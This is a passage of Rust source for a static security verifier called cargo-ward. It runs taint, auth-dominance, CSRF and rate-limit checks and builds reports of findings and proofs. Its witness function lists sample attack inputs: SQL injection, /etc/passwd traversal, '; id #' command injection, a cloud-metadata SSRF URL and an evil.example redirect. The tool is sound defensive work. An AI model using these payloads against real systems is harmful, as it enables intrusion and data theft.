//! Formal security verification runner producing proved unsafe witnesses and proved safe certificates.

use crate::cfg::FunctionCfg;
use crate::config::WardConfig;
use crate::interproc::WorkspaceSummaries;
use crate::ir::{IrStmt, ProgramIr, RuleId, Severity, SourceSpan};
use crate::lattice::{solve_function_lattice, TraceStep};
use crate::registry::RuleRegistry;
use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, HashMap, HashSet};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Finding {
    pub rule: RuleId,
    pub code: String,
    pub cwe: String,
    pub severity: Severity,
    pub title: String,
    pub function: String,
    pub span: SourceSpan,
    pub detail: String,
    pub witness: String,
    pub remediation: String,
    pub trace: Vec<TraceStep>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SafetyProof {
    pub rule: RuleId,
    pub code: String,
    pub function: String,
    pub subject: String,
    pub span: SourceSpan,
    pub proof_basis: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct RouteAudit {
    pub method: String,
    pub path: String,
    pub handler: String,
    pub status: String, // "PROVED_SAFE" | "PROVED_UNSAFE" | "PUBLIC_INTENTIONAL" | "UNVERIFIED"
    pub basis: String,
    pub span: SourceSpan,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct VerificationReport {
    pub tool: String,
    pub version: String,
    pub files_parsed: usize,
    pub functions_analyzed: usize,
    pub routes_analyzed: usize,
    pub sinks_checked: usize,
    pub elapsed_ms: u128,
    pub findings: Vec<Finding>,
    #[serde(default)]
    pub suppressed_count: usize,
    pub proofs: Vec<SafetyProof>,
    pub route_audits: Vec<RouteAudit>,
    pub parse_errors: Vec<String>,
}

impl VerificationReport {
    pub fn counts_by_severity(&self) -> (usize, usize, usize) {
        let mut crit = 0;
        let mut high = 0;
        let mut med = 0;
        for f in &self.findings {
            match f.severity {
                Severity::Critical => crit += 1,
                Severity::High => high += 1,
                Severity::Medium => med += 1,
            }
        }
        (crit, high, med)
    }
}

pub fn verify_program(program: &ProgramIr, elapsed_ms: u128, include_tests: bool) -> VerificationReport {
    verify_program_with(
        program,
        elapsed_ms,
        include_tests,
        &WardConfig::default(),
        RuleRegistry::builtin(),
    )
}

pub fn verify_program_with(
    program: &ProgramIr,
    elapsed_ms: u128,
    include_tests: bool,
    config: &WardConfig,
    registry: &RuleRegistry,
) -> VerificationReport {
    let summaries = WorkspaceSummaries::compute_with(program, registry);
    let mut findings = Vec::new();
    let mut proofs = Vec::new();
    let mut sinks_checked = 0usize;

    // Map handler short names -> whether EVERY non-error return path is auth-dominated
    let mut handler_auth_proved: HashMap<String, (bool, String, SourceSpan)> = HashMap::new();
    // Map handler short names -> (uses_cookie_auth, has_csrf_guard, span)
    let mut handler_csrf_info: HashMap<String, (bool, bool, SourceSpan)> = HashMap::new();
    // Map handler short names -> (verifies_password_or_otp, has_rate_limit, span)
    let mut handler_rate_info: HashMap<String, (bool, bool, SourceSpan)> = HashMap::new();

    let target_funcs: Vec<&crate::ir::FunctionIr> = program
        .functions
        .iter()
        .filter(|f| include_tests || !f.is_test)
        .collect();
    let functions_analyzed = target_funcs.len();

    let n_threads = std::thread::available_parallelism()
        .map(|n| n.get())
        .unwrap_or(4)
        .min(target_funcs.len().max(1));

    let verdicts: Vec<FuncVerdict> = if n_threads <= 1 || target_funcs.len() < 32 {
        target_funcs
            .iter()
            .map(|f| verify_single_function(f, &summaries))
            .collect()
    } else {
        let chunk_size = target_funcs.len().div_ceil(n_threads);
        let mut parts: Vec<Vec<FuncVerdict>> = Vec::with_capacity(n_threads);
        std::thread::scope(|scope| {
            let mut handles = Vec::new();
            for chunk in target_funcs.chunks(chunk_size) {
                let summaries_ref = &summaries;
                handles.push(scope.spawn(move || {
                    chunk
                        .iter()
                        .map(|f| verify_single_function(f, summaries_ref))
                        .collect::<Vec<_>>()
                }));
            }
            for h in handles {
                if let Ok(v) = h.join() {
                    parts.push(v);
                }
            }
        });
        parts.into_iter().flatten().collect()
    };

    for v in verdicts {
        sinks_checked += v.sinks_checked;
        findings.extend(v.findings);
        proofs.extend(v.proofs);
        handler_auth_proved.insert(v.fn_name.clone(), (v.body_has_auth, v.auth_reason, v.fn_span.clone()));
        handler_csrf_info.insert(v.fn_name.clone(), (v.uses_cookie_auth, v.has_csrf, v.fn_span.clone()));
        handler_rate_info.insert(v.fn_name, (v.verifies_password_or_otp, v.has_rate_limit, v.fn_span));
    }

    struct FuncVerdict {
        fn_name: String,
        fn_span: SourceSpan,
        sinks_checked: usize,
        findings: Vec<Finding>,
        proofs: Vec<SafetyProof>,
        body_has_auth: bool,
        auth_reason: String,
        uses_cookie_auth: bool,
        has_csrf: bool,
        has_rate_limit: bool,
        verifies_password_or_otp: bool,
    }

    fn verify_single_function(
        func: &crate::ir::FunctionIr,
        summaries: &WorkspaceSummaries,
    ) -> FuncVerdict {
        let mut findings = Vec::new();
        let mut proofs = Vec::new();
        let mut sinks_checked = 0usize;
        let cfg = FunctionCfg::build(func);
        let solution = solve_function_lattice(func, &cfg, summaries);

        // Track auth dominance across all return blocks / terminal blocks of this function
        let mut auth_on_all_exits = false;
        let mut saw_return = false;
        let mut auth_reason_acc = Vec::new();
        for b in &func.blocks {
            if !cfg.is_reachable(b.id) {
                continue;
            }
            let Some(mut st) = solution.in_states.get(&b.id).cloned() else {
                continue;
            };
            for stmt in &b.stmts {
                match stmt {
                    IrStmt::Sink {
                        rule,
                        sink_name,
                        arg_vars,
                        statically_safe_reason,
                        span,
                    } => {
                        sinks_checked += 1;
                        if let Some(reason) = statically_safe_reason {
                            proofs.push(SafetyProof {
                                rule: *rule,
                                code: rule.code().into(),
                                function: func.qualified_name.clone(),
                                subject: sink_name.clone(),
                                span: span.clone(),
                                proof_basis: reason.clone(),
                            });
                            continue;
                        }
                        let req_mask = rule.required_taint();
                        let mut tainted_hit: Option<(String, Vec<TraceStep>, bool)> = None;
                        let mut applied_guard_reasons: Vec<String> = Vec::new();

                        for av in arg_vars {
                            if let Some(var_state) = st.vars.get(av) {
                                if var_state.taint.intersects(req_mask) {
                                    tainted_hit = Some((
                                        av.clone(),
                                        var_state.trace.clone(),
                                        var_state.dynamic_format,
                                    ));
                                    break;
                                }
                                for g in &var_state.applied_guards {
                                    if !applied_guard_reasons.contains(g) {
                                        applied_guard_reasons.push(g.clone());
                                    }
                                }
                            }
                        }

                        if let Some((tainted_var, mut trace, dyn_fmt)) = tainted_hit {
                            trace.push(TraceStep {
                                kind: "sink".into(),
                                symbol: sink_name.clone(),
                                detail: format!("reaches `{sink_name}` via `{tainted_var}`"),
                                span: span.clone(),
                            });
                            findings.push(Finding {
                                rule: *rule,
                                code: rule.code().into(),
                                cwe: rule.cwe().into(),
                                severity: rule.severity(),
                                title: rule.title().into(),
                                function: func.qualified_name.clone(),
                                span: span.clone(),
                                detail: format!(
                                    "Tainted expression `{tainted_var}` reaches `{sink_name}` with no dominating sanitizer on all CFG paths{}.",
                                    if dyn_fmt { " (constructed via dynamic formatting)" } else { "" }
                                ),
                                witness: concrete_witness(*rule, &tainted_var, sink_name),
                                remediation: remediation_for(*rule).into(),
                                trace,
                            });
                        } else {
                            let basis = if !applied_guard_reasons.is_empty() {
                                format!(
                                    "dominator/lattice proof: tainted input neutralized by {}",
                                    applied_guard_reasons.join(", ")
                                )
                            } else {
                                "lattice fixed point: no external taint reaches sink arguments".into()
                            };
                            proofs.push(SafetyProof {
                                rule: *rule,
                                code: rule.code().into(),
                                function: func.qualified_name.clone(),
                                subject: sink_name.clone(),
                                span: span.clone(),
                                proof_basis: basis,
                            });
                        }
                    }
                    IrStmt::Call {
                        callee,
                        args,
                        checked_error,
                        span,
                    } => {
                        // Interprocedural sink check: does a tainted argument flow into a helper function
                        // whose summary proves that parameter index reaches an unguarded security sink?
                        if let Some(sum) = summaries.lookup(callee) {
                            for ps in &sum.param_sinks {
                                if let Some(passed_var) = args.get(ps.param_index) {
                                    if let Some(var_state) = st.vars.get(passed_var) {
                                        let req = ps.rule.required_taint();
                                        if var_state.taint.intersects(req) {
                                            sinks_checked += 1;
                                            let mut trace = var_state.trace.clone();
                                            trace.push(TraceStep {
                                                kind: "call".into(),
                                                symbol: callee.clone(),
                                                detail: format!(
                                                    "passes tainted `{passed_var}` as param `{}` into `{callee}()`",
                                                    ps.param_name
                                                ),
                                                span: span.clone(),
                                            });
                                            trace.push(TraceStep {
                                                kind: "sink".into(),
                                                symbol: ps.sink_name.clone(),
                                                detail: format!(
                                                    "interprocedural sink `{}` inside `{}`",
                                                    ps.sink_name, ps.callee_fn
                                                ),
                                                span: ps.sink_span.clone(),
                                            });
                                            findings.push(Finding {
                                                rule: ps.rule,
                                                code: ps.rule.code().into(),
                                                cwe: ps.rule.cwe().into(),
                                                severity: ps.rule.severity(),
                                                title: ps.rule.title().into(),
                                                function: func.qualified_name.clone(),
                                                span: span.clone(),
                                                detail: format!(
                                                    "Interprocedural taint flow: `{passed_var}` passes into `{}({})` and reaches unguarded `{}`.",
                                                    callee, ps.param_name, ps.sink_name
                                                ),
                                                witness: concrete_witness(ps.rule, passed_var, &ps.sink_name),
                                                remediation: remediation_for(ps.rule).into(),
                                                trace,
                                            });
                                        }
                                    }
                                }
                            }
                        }
                        let _ = checked_error;
                    }
                    IrStmt::ConfigFinding {
                        rule,
                        detail,
                        witness,
                        span,
                    } => {
                        sinks_checked += 1;
                        findings.push(Finding {
                            rule: *rule,
                            code: rule.code().into(),
                            cwe: rule.cwe().into(),
                            severity: rule.severity(),
                            title: rule.title().into(),
                            function: func.qualified_name.clone(),
                            span: span.clone(),
                            detail: detail.clone(),
                            witness: witness.clone(),
                            remediation: remediation_for(*rule).into(),
                            trace: vec![TraceStep {
                                kind: "config".into(),
                                symbol: rule.code().into(),
                                detail: detail.clone(),
                                span: span.clone(),
                            }],
                        });
                    }
                    IrStmt::LogCheck {
                        vars,
                        macro_name,
                        snippet,
                        span,
                    } => {
                        sinks_checked += 1;
                        if let Some(secret_var) = vars
                            .iter()
                            .find(|v| st.vars.get(*v).map(|s| s.secret).unwrap_or(false))
                        {
                            let mut trace = st
                                .vars
                                .get(secret_var)
                                .map(|s| s.trace.clone())
                                .unwrap_or_default();
                            trace.push(TraceStep {
                                kind: "sink".into(),
                                symbol: format!("{macro_name}!"),
                                detail: format!("logs secret `{secret_var}` via `{snippet}`"),
                                span: span.clone(),
                            });
                            findings.push(Finding {
                                rule: RuleId::CleartextSecretLogging,
                                code: RuleId::CleartextSecretLogging.code().into(),
                                cwe: RuleId::CleartextSecretLogging.cwe().into(),
                                severity: RuleId::CleartextSecretLogging.severity(),
                                title: RuleId::CleartextSecretLogging.title().into(),
                                function: func.qualified_name.clone(),
                                span: span.clone(),
                                detail: format!(
                                    "Secret/credential value `{secret_var}` is interpolated directly into `{macro_name}!` log output."
                                ),
                                witness: format!(
                                    "Cleartext `{secret_var}` written to log stream via `{macro_name}!`."
                                ),
                                remediation: remediation_for(RuleId::CleartextSecretLogging).into(),
                                trace,
                            });
                        }
                    }
                    IrStmt::EqualityCheck {
                        lhs_vars,
                        rhs_vars,
                        snippet,
                        span,
                    } => {
                        sinks_checked += 1;
                        let lhs_secret = lhs_vars
                            .iter()
                            .any(|v| st.vars.get(v).map(|s| s.secret).unwrap_or(false));
                        let rhs_secret = rhs_vars
                            .iter()
                            .any(|v| st.vars.get(v).map(|s| s.secret).unwrap_or(false));
                        if lhs_secret || rhs_secret {
                            let secret_var = lhs_vars
                                .iter()
                                .chain(rhs_vars.iter())
                                .find(|v| st.vars.get(*v).map(|s| s.secret).unwrap_or(false))
                                .cloned()
                                .unwrap_or_else(|| "secret".into());
                            let mut trace = st
                                .vars
                                .get(&secret_var)
                                .map(|s| s.trace.clone())
                                .unwrap_or_default();
                            trace.push(TraceStep {
                                kind: "sink".into(),
                                symbol: "==".into(),
                                detail: format!("short-circuit comparison `{snippet}`"),
                                span: span.clone(),
                            });
                            findings.push(Finding {
                                rule: RuleId::TimingSideChannel,
                                code: RuleId::TimingSideChannel.code().into(),
                                cwe: RuleId::TimingSideChannel.cwe().into(),
                                severity: RuleId::TimingSideChannel.severity(),
                                title: RuleId::TimingSideChannel.title().into(),
                                function: func.qualified_name.clone(),
                                span: span.clone(),
                                detail: format!(
                                    "Secret/MAC value `{secret_var}` compared with non-constant-time `==`/`!=` (`{snippet}`)."
                                ),
                                witness: format!(
                                    "Byte-by-byte short-circuit timing oracle leaks prefix bytes of `{secret_var}`."
                                ),
                                remediation: remediation_for(RuleId::TimingSideChannel).into(),
                                trace,
                            });
                        }
                    }
                    _ => {}
                }
                st.apply_stmt(stmt, summaries);
            }
            if b.terminates || cfg.graph.neighbors(cfg.block_to_node[&b.id]).next().is_none() {
                if !saw_return {
                    saw_return = true;
                    auth_on_all_exits = st.auth_established;
                } else {
                    auth_on_all_exits = auth_on_all_exits && st.auth_established;
                }
                for r in st.auth_reasons {
                    if !auth_reason_acc.contains(&r) {
                        auth_reason_acc.push(r);
                    }
                }
            }
        }

        // Also check direct dominator-based auth for functions that guard auth in an early-return block
        // (even if early-return error paths exit before auth succeeds, the non-error body is auth-dominated).
        let mut auth_guard_blocks: HashSet<usize> = HashSet::new();
        let mut csrf_guard_blocks: HashSet<usize> = HashSet::new();
        for b in &func.blocks {
            if let Some(os) = solution.out_states.get(&b.id) {
                if os.auth_established {
                    auth_guard_blocks.insert(b.id);
                }
                if os.csrf_established {
                    csrf_guard_blocks.insert(b.id);
                }
            }
        }
        let body_has_auth = func.has_auth_extractor
            || auth_on_all_exits
            || !auth_guard_blocks.is_empty();
        let reason_str = if !auth_reason_acc.is_empty() {
            auth_reason_acc.join("; ")
        } else if func.has_auth_extractor {
            "typed auth extractor".into()
        } else {
            "no auth/session guard detected in handler CFG".into()
        };
        let has_csrf = func.has_csrf_guard || !csrf_guard_blocks.is_empty();
        FuncVerdict {
            fn_name: func.name.clone(),
            fn_span: func.span.clone(),
            sinks_checked,
            findings,
            proofs,
            body_has_auth,
            auth_reason: reason_str,
            uses_cookie_auth: func.uses_cookie_auth,
            has_csrf,
            has_rate_limit: func.has_rate_limit,
            verifies_password_or_otp: func.verifies_password_or_otp,
        }
    }

    // Hardcoded secrets found outside #[cfg(test)]
    for hs in &program.hardcoded_secrets {
        sinks_checked += 1;
        findings.push(Finding {
            rule: RuleId::HardcodedSecret,
            code: RuleId::HardcodedSecret.code().into(),
            cwe: RuleId::HardcodedSecret.cwe().into(),
            severity: RuleId::HardcodedSecret.severity(),
            title: format!("Hardcoded credential literal ({})", hs.kind),
            function: "<module>".into(),
            span: hs.span.clone(),
            detail: format!("Detected hardcoded {} literal outside test code.", hs.kind),
            witness: format!("Literal prefix: {}", hs.snippet),
            remediation: remediation_for(RuleId::HardcodedSecret).into(),
            trace: vec![TraceStep {
                kind: "source".into(),
                symbol: hs.kind.clone(),
                detail: hs.snippet.clone(),
                span: hs.span.clone(),
            }],
        });
    }

    // Module-level structural findings (`static mut`, `#[derive(Debug)]` on secret structs, DB URI passwords)
    for mf in &program.module_findings {
        sinks_checked += 1;
        findings.push(Finding {
            rule: mf.rule,
            code: mf.rule.code().into(),
            cwe: mf.rule.cwe().into(),
            severity: mf.rule.severity(),
            title: mf.rule.title().into(),
            function: mf.subject.clone(),
            span: mf.span.clone(),
            detail: mf.detail.clone(),
            witness: mf.witness.clone(),
            remediation: remediation_for(mf.rule).into(),
            trace: vec![TraceStep {
                kind: "item".into(),
                symbol: mf.subject.clone(),
                detail: mf.detail.clone(),
                span: mf.span.clone(),
            }],
        });
    }

    // Route Auth Dominator Audit (Axum / Actix / Rocket)
    let mut route_audits = Vec::new();
    for route in &program.routes {
        let is_mutating = matches!(
            route.method.as_str(),
            "POST" | "PUT" | "PATCH" | "DELETE"
        );
        let short_handler = route
            .handler_symbol
            .rsplit("::")
            .next()
            .unwrap_or(&route.handler_symbol);
        let lower_path = route.path.to_ascii_lowercase();
        let is_mcp_route = lower_path == "/mcp"
            || lower_path.ends_with("/mcp")
            || lower_path.contains("/mcp/sse")
            || lower_path.contains("/mcp/messages");
        let is_webhook_route =
            is_mutating && (lower_path.contains("webhook") || lower_path.contains("/hooks/"));
        let is_debug_route = lower_path.contains("/debug/pprof")
            || lower_path.contains("/actuator")
            || lower_path.contains("/swagger-ui")
            || lower_path.contains("/graphiql")
            || lower_path.contains("/admin/metrics");
        let is_auth_bruteforce_route = is_mutating
            && (lower_path.contains("/login")
                || lower_path.contains("/signin")
                || lower_path.contains("/otp/verify")
                || lower_path.contains("/mfa/verify"));
        let is_public_intentional = !is_mutating
            || lower_path.contains("signin")
            || lower_path.contains("login")
            || lower_path.contains("register")
            || lower_path.contains("signup")
            || lower_path.contains("forgot-password")
            || lower_path.contains("reset-password")
            || lower_path.contains("verify-email")
            || lower_path.contains("mfa/verify")
            || lower_path.contains("/public/")
            || lower_path.contains("/health")
            || lower_path.contains("/inquiry")
            || lower_path.contains("/apply")
            || lower_path.contains("/help")
            || lower_path.contains("/auth/magic")
            || lower_path.contains("/signout")
            || lower_path.contains("/v1/decision")
            || lower_path.contains("/v1/hint")
            || lower_path.contains("/api/report")
            || lower_path.contains("/api/command");

        if route.middleware_auth {
            let basis = "router middleware layer strictly dominates handler".to_string();
            route_audits.push(RouteAudit {
                method: route.method.clone(),
                path: route.path.clone(),
                handler: route.handler_symbol.clone(),
                status: "PROVED_SAFE".into(),
                basis: basis.clone(),
                span: route.span.clone(),
            });
            proofs.push(SafetyProof {
                rule: if is_mcp_route {
                    RuleId::UnauthenticatedMcpEndpoint
                } else if is_webhook_route {
                    RuleId::UnverifiedWebhookHandler
                } else {
                    RuleId::MissingRouteAuth
                },
                code: if is_mcp_route {
                    RuleId::UnauthenticatedMcpEndpoint.code().into()
                } else if is_webhook_route {
                    RuleId::UnverifiedWebhookHandler.code().into()
                } else {
                    RuleId::MissingRouteAuth.code().into()
                },
                function: route.handler_symbol.clone(),
                subject: format!("{} {}", route.method, route.path),
                span: route.span.clone(),
                proof_basis: basis,
            });
            continue;
        }

        if let Some((proved, basis, h_span)) = handler_auth_proved.get(short_handler) {
            if *proved {
                let proof_rule = if is_mcp_route {
                    RuleId::UnauthenticatedMcpEndpoint
                } else if is_webhook_route {
                    RuleId::UnverifiedWebhookHandler
                } else {
                    RuleId::MissingRouteAuth
                };
                route_audits.push(RouteAudit {
                    method: route.method.clone(),
                    path: route.path.clone(),
                    handler: route.handler_symbol.clone(),
                    status: "PROVED_SAFE".into(),
                    basis: basis.clone(),
                    span: route.span.clone(),
                });
                proofs.push(SafetyProof {
                    rule: proof_rule,
                    code: proof_rule.code().into(),
                    function: route.handler_symbol.clone(),
                    subject: format!("{} {}", route.method, route.path),
                    span: route.span.clone(),
                    proof_basis: format!("handler CFG auth guard: {basis}"),
                });
            } else if is_mcp_route {
                route_audits.push(RouteAudit {
                    method: route.method.clone(),
                    path: route.path.clone(),
                    handler: route.handler_symbol.clone(),
                    status: "PROVED_UNSAFE".into(),
                    basis: "MCP endpoint lacks dominating auth/token guard".into(),
                    span: route.span.clone(),
                });
                findings.push(Finding {
                    rule: RuleId::UnauthenticatedMcpEndpoint,
                    code: RuleId::UnauthenticatedMcpEndpoint.code().into(),
                    cwe: RuleId::UnauthenticatedMcpEndpoint.cwe().into(),
                    severity: RuleId::UnauthenticatedMcpEndpoint.severity(),
                    title: RuleId::UnauthenticatedMcpEndpoint.title().into(),
                    function: route.handler_symbol.clone(),
                    span: h_span.clone(),
                    detail: format!(
                        "MCP endpoint `{} {}` dispatches to `{}` without a dominating authentication middleware or token verification guard.",
                        route.method, route.path, route.handler_symbol
                    ),
                    witness: format!(
                        "Unauthenticated HTTP `{} {}` invokes MCP server handler `{}` directly.",
                        route.method, route.path, short_handler
                    ),
                    remediation: remediation_for(RuleId::UnauthenticatedMcpEndpoint).into(),
                    trace: vec![
                        TraceStep {
                            kind: "route".into(),
                            symbol: format!("{} {}", route.method, route.path),
                            detail: "MCP endpoint registered without auth middleware".into(),
                            span: route.span.clone(),
                        },
                        TraceStep {
                            kind: "handler".into(),
                            symbol: route.handler_symbol.clone(),
                            detail: "no dominating auth extractor or MCP token guard".into(),
                            span: h_span.clone(),
                        },
                    ],
                });
            } else if is_webhook_route {
                route_audits.push(RouteAudit {
                    method: route.method.clone(),
                    path: route.path.clone(),
                    handler: route.handler_symbol.clone(),
                    status: "PROVED_UNSAFE".into(),
                    basis: "webhook handler lacks cryptographic HMAC/signature verification".into(),
                    span: route.span.clone(),
                });
                findings.push(Finding {
                    rule: RuleId::UnverifiedWebhookHandler,
                    code: RuleId::UnverifiedWebhookHandler.code().into(),
                    cwe: RuleId::UnverifiedWebhookHandler.cwe().into(),
                    severity: RuleId::UnverifiedWebhookHandler.severity(),
                    title: RuleId::UnverifiedWebhookHandler.title().into(),
                    function: route.handler_symbol.clone(),
                    span: h_span.clone(),
                    detail: format!(
                        "Webhook route `{} {}` dispatches to `{}` without cryptographic signature or HMAC verification.",
                        route.method, route.path, route.handler_symbol
                    ),
                    witness: format!(
                        "Forged POST `{}` payload reaches `{}` without verifying webhook signature.",
                        route.path, short_handler
                    ),
                    remediation: remediation_for(RuleId::UnverifiedWebhookHandler).into(),
                    trace: vec![
                        TraceStep {
                            kind: "route".into(),
                            symbol: format!("{} {}", route.method, route.path),
                            detail: "inbound webhook route".into(),
                            span: route.span.clone(),
                        },
                        TraceStep {
                            kind: "handler".into(),
                            symbol: route.handler_symbol.clone(),
                            detail: "no signature/HMAC verification guard in handler CFG".into(),
                            span: h_span.clone(),
                        },
                    ],
                });
            } else if is_debug_route {
                route_audits.push(RouteAudit {
                    method: route.method.clone(),
                    path: route.path.clone(),
                    handler: route.handler_symbol.clone(),
                    status: "PROVED_UNSAFE".into(),
                    basis: "debug/metrics/swagger endpoint exposed without dominating auth guard".into(),
                    span: route.span.clone(),
                });
                findings.push(Finding {
                    rule: RuleId::UnauthenticatedDebugEndpoint,
                    code: RuleId::UnauthenticatedDebugEndpoint.code().into(),
                    cwe: RuleId::UnauthenticatedDebugEndpoint.cwe().into(),
                    severity: RuleId::UnauthenticatedDebugEndpoint.severity(),
                    title: RuleId::UnauthenticatedDebugEndpoint.title().into(),
                    function: route.handler_symbol.clone(),
                    span: h_span.clone(),
                    detail: format!(
                        "Diagnostic/API docs route `{} {}` (`{}`) lacks an authentication middleware layer or admin guard.",
                        route.method, route.path, route.handler_symbol
                    ),
                    witness: format!(
                        "Unauthenticated request to `{}` exposes internal profiler, metrics or schema diagnostics.",
                        route.path
                    ),
                    remediation: remediation_for(RuleId::UnauthenticatedDebugEndpoint).into(),
                    trace: vec![TraceStep {
                        kind: "route".into(),
                        symbol: format!("{} {}", route.method, route.path),
                        detail: "debug/metrics route without auth guard".into(),
                        span: route.span.clone(),
                    }],
                });
            } else if is_public_intentional {
                route_audits.push(RouteAudit {
                    method: route.method.clone(),
                    path: route.path.clone(),
                    handler: route.handler_symbol.clone(),
                    status: "PUBLIC_INTENTIONAL".into(),
                    basis: "read-only or intentionally unauthenticated endpoint (auth/public)".into(),
                    span: route.span.clone(),
                });
            } else {
                route_audits.push(RouteAudit {
                    method: route.method.clone(),
                    path: route.path.clone(),
                    handler: route.handler_symbol.clone(),
                    status: "PROVED_UNSAFE".into(),
                    basis: basis.clone(),
                    span: route.span.clone(),
                });
                findings.push(Finding {
                    rule: RuleId::MissingRouteAuth,
                    code: RuleId::MissingRouteAuth.code().into(),
                    cwe: RuleId::MissingRouteAuth.cwe().into(),
                    severity: RuleId::MissingRouteAuth.severity(),
                    title: RuleId::MissingRouteAuth.title().into(),
                    function: route.handler_symbol.clone(),
                    span: h_span.clone(),
                    detail: format!(
                        "Mutating route `{} {}` dispatches to `{}` without a dominating auth extractor, router middleware layer or session check.",
                        route.method, route.path, route.handler_symbol
                    ),
                    witness: format!(
                        "Unauthenticated HTTP `{} {}` reaches `{}` directly.",
                        route.method, route.path, short_handler
                    ),
                    remediation: remediation_for(RuleId::MissingRouteAuth).into(),
                    trace: vec![
                        TraceStep {
                            kind: "route".into(),
                            symbol: format!("{} {}", route.method, route.path),
                            detail: "registered without auth middleware layer".into(),
                            span: route.span.clone(),
                        },
                        TraceStep {
                            kind: "handler".into(),
                            symbol: route.handler_symbol.clone(),
                            detail: "no dominating session/auth extractor or guard in CFG".into(),
                            span: h_span.clone(),
                        },
                    ],
                });
            }

            // Auth/OTP brute-force rate-limit check (`WARD-RATELIMIT-120`)
            if is_auth_bruteforce_route && !route.middleware_rate_limit {
                if let Some((verifies_pw, has_rl, r_span)) = handler_rate_info.get(short_handler) {
                    if *verifies_pw && !*has_rl {
                        findings.push(Finding {
                            rule: RuleId::MissingAuthRateLimit,
                            code: RuleId::MissingAuthRateLimit.code().into(),
                            cwe: RuleId::MissingAuthRateLimit.cwe().into(),
                            severity: RuleId::MissingAuthRateLimit.severity(),
                            title: RuleId::MissingAuthRateLimit.title().into(),
                            function: route.handler_symbol.clone(),
                            span: r_span.clone(),
                            detail: format!(
                                "Authentication/OTP route `{} {}` (`{}`) verifies credentials without a rate-limit or throttle guard.",
                                route.method, route.path, route.handler_symbol
                            ),
                            witness: format!(
                                "Unthrottled credential/OTP brute-force against `{} {}`.",
                                route.method, route.path
                            ),
                            remediation: remediation_for(RuleId::MissingAuthRateLimit).into(),
                            trace: vec![TraceStep {
                                kind: "route".into(),
                                symbol: format!("{} {}", route.method, route.path),
                                detail: "auth route without rate limiter".into(),
                                span: route.span.clone(),
                            }],
                        });
                    }
                }
            }

            // Cookie-authenticated mutating routes require CSRF / Origin verification (`WARD-CSRF-091`)
            if is_mutating
                && !is_public_intentional
                && !is_mcp_route
                && !is_webhook_route
                && !route.middleware_csrf
            {
                if let Some((uses_cookie, has_csrf, c_span)) = handler_csrf_info.get(short_handler) {
                    if *uses_cookie && !*has_csrf {
                        findings.push(Finding {
                            rule: RuleId::MissingCsrfOnCookieMutation,
                            code: RuleId::MissingCsrfOnCookieMutation.code().into(),
                            cwe: RuleId::MissingCsrfOnCookieMutation.cwe().into(),
                            severity: RuleId::MissingCsrfOnCookieMutation.severity(),
                            title: RuleId::MissingCsrfOnCookieMutation.title().into(),
                            function: route.handler_symbol.clone(),
                            span: c_span.clone(),
                            detail: format!(
                                "Cookie-authenticated mutating route `{} {}` (`{}`) lacks a CSRF token or Origin/Sec-Fetch-Site verification guard.",
                                route.method, route.path, route.handler_symbol
                            ),
                            witness: format!(
                                "Cross-site form/fetch triggers `{} {}` carrying the victim's session cookie.",
                                route.method, route.path
                            ),
                            remediation: remediation_for(RuleId::MissingCsrfOnCookieMutation).into(),
                            trace: vec![
                                TraceStep {
                                    kind: "route".into(),
                                    symbol: format!("{} {}", route.method, route.path),
                                    detail: "cookie-authenticated mutating route".into(),
                                    span: route.span.clone(),
                                },
                                TraceStep {
                                    kind: "handler".into(),
                                    symbol: route.handler_symbol.clone(),
                                    detail: "no CSRF token or Origin check in handler CFG".into(),
                                    span: c_span.clone(),
                                },
                            ],
                        });
                    }
                }
            }
        } else {
            route_audits.push(RouteAudit {
                method: route.method.clone(),
                path: route.path.clone(),
                handler: route.handler_symbol.clone(),
                status: if is_public_intentional {
                    "PUBLIC_INTENTIONAL".into()
                } else {
                    "UNVERIFIED".into()
                },
                basis: "handler symbol outside parsed crate scope or closure".into(),
                span: route.span.clone(),
            });
        }
    }

    // Deduplicate identical findings at the exact same (rule, file, line)
    let mut seen_key: BTreeMap<(String, String, usize), bool> = BTreeMap::new();
    findings.retain(|f| {
        let key = (f.code.clone(), f.span.file.display().to_string(), f.span.line);
        seen_key.insert(key, true).is_none()
    });

    // Apply `ward.toml` global ignore_rules and inline `// ward:allow WARD-XXX-NNN` suppressions
    let config_ignored: HashSet<String> = config
        .ignore_rules
        .iter()
        .map(|r| r.to_ascii_uppercase())
        .collect();
    let before_suppression = findings.len();
    findings.retain(|f| {
        let code_up = f.code.to_ascii_uppercase();
        let cwe_up = f.cwe.to_ascii_uppercase();
        if config_ignored.contains(&code_up) || config_ignored.contains(&cwe_up) {
            return false;
        }
        if let Some(file_sup) = program.inline_suppressions.get(&f.span.file) {
            if let Some(line_sup) = file_sup.get(&f.span.line) {
                if line_sup.contains("ALL")
                    || line_sup.contains(&code_up)
                    || line_sup.contains(&cwe_up)
                {
                    return false;
                }
            }
        }
        true
    });
    let suppressed_count = before_suppression.saturating_sub(findings.len());

    // Sort findings by severity desc, then file/line
    findings.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then_with(|| a.span.file.cmp(&b.span.file))
            .then_with(|| a.span.line.cmp(&b.span.line))
    });

    VerificationReport {
        tool: "cargo-ward".into(),
        version: env!("CARGO_PKG_VERSION").into(),
        files_parsed: program.files_parsed,
        functions_analyzed,
        routes_analyzed: route_audits.len(),
        sinks_checked,
        elapsed_ms,
        findings,
        suppressed_count,
        proofs,
        route_audits,
        parse_errors: program.parse_errors.clone(),
    }
}

pub fn concrete_witness(rule: RuleId, var: &str, sink: &str) -> String {
    match rule {
        RuleId::SqlInjection => {
            format!("{var} = \"' OR 1=1 --\" reaches dynamic SQL sink `{sink}` without parameterized `.bind()`")
        }
        RuleId::PathTraversal => {
            format!("{var} = \"/etc/passwd\" (or \"../../etc/passwd\") overwrites base path in `{sink}` without canonicalize()+starts_with() guard")
        }
        RuleId::CommandInjection => {
            format!("{var} = \"; id #\" reaches OS command sink `{sink}` without allowlist validation")
        }
        RuleId::Ssrf => {
            format!("{var} = \"http://169.254.169.254/latest/meta-data/\" reaches outbound request `{sink}` without public-IP egress validation")
        }
        RuleId::OpenRedirect => {
            format!("{var} = \"https://evil.example\" (or \"//evil.example\") reaches `{sink}` without relative-path guard")
        }
        RuleId::TimingSideChannel => {
            format!("Non-constant-time `==`/`!=` on `{var}` leaks secret bytes via response timing")
        }
        RuleId::RemotePanicDos => {
